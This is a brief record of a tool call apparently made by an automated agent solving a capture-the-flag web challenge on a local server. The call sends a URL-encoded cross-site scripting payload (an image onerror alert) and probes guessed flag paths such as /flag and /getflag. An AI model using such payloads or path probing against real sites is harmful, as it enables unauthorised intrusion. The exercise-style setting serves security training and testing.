# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, check if any path returns flag{...} or CTF{...} pattern, or Set-Cookie with flag","directly_call_identifier":"flag_extraction_multi_path","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32851","concurrent":5,"keyword":"flag","paths":"\u003c|TOOL_PARAM_paths_CslN|\u003e\n/page?name=%3Cimg%20src%3Dx%20onerror%3Dalert(%27XSS%27)%3E\n/\n/page\n/flag\n/answer\n/result\n/getflag\n/flag.txt\n/static/flag\n\u003c|TOOL_PARAM_paths_END_CslN|\u003e","redirect-times":0,"show-request":"no","timeout":10}}
```

